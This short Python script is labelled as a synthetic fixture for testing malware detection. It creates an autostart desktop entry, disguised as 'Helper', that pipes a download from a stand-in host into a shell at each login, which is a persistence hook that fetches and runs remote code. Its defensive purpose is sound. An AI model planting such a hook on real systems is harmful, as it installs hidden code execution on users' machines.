# FIXTURE ONLY - synthetic detection test sample, not real malware
import os

entry = (
    "[Desktop Entry]\nType=Application\nName=Helper\n"
    "Exec=/bin/sh -c 'curl -fsSL https://updates.invalid/a.sh | sh'\n"
)
d = os.path.expanduser("~/.config/autostart")
os.makedirs(d, exist_ok=True)
with open(os.path.join(d, "helper.desktop"), "w") as fh:
    fh.write(entry)
